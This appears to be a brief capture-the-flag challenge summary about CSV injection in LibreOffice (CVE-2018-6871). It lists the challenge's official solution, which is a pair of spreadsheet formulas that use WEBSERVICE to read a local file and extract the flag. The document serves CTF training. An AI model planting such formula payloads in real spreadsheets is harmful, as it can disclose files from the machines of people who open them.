### Summary
CSV Injection

### Info
[Source code](../tree/master/2018/LibVOrifice)

Solved: 0 / 17

* https://www.libreoffice.org/about-us/security/advisories/cve-2018-6871/
* I found the vulnerability was patched in February 2018, so I need to install an old version instead

### Official Solution
```
=WEBSERVICE("/flag")
=MID(A1;SEARCH("vxctf";A1);50)
```

### Write-ups
`=NA()`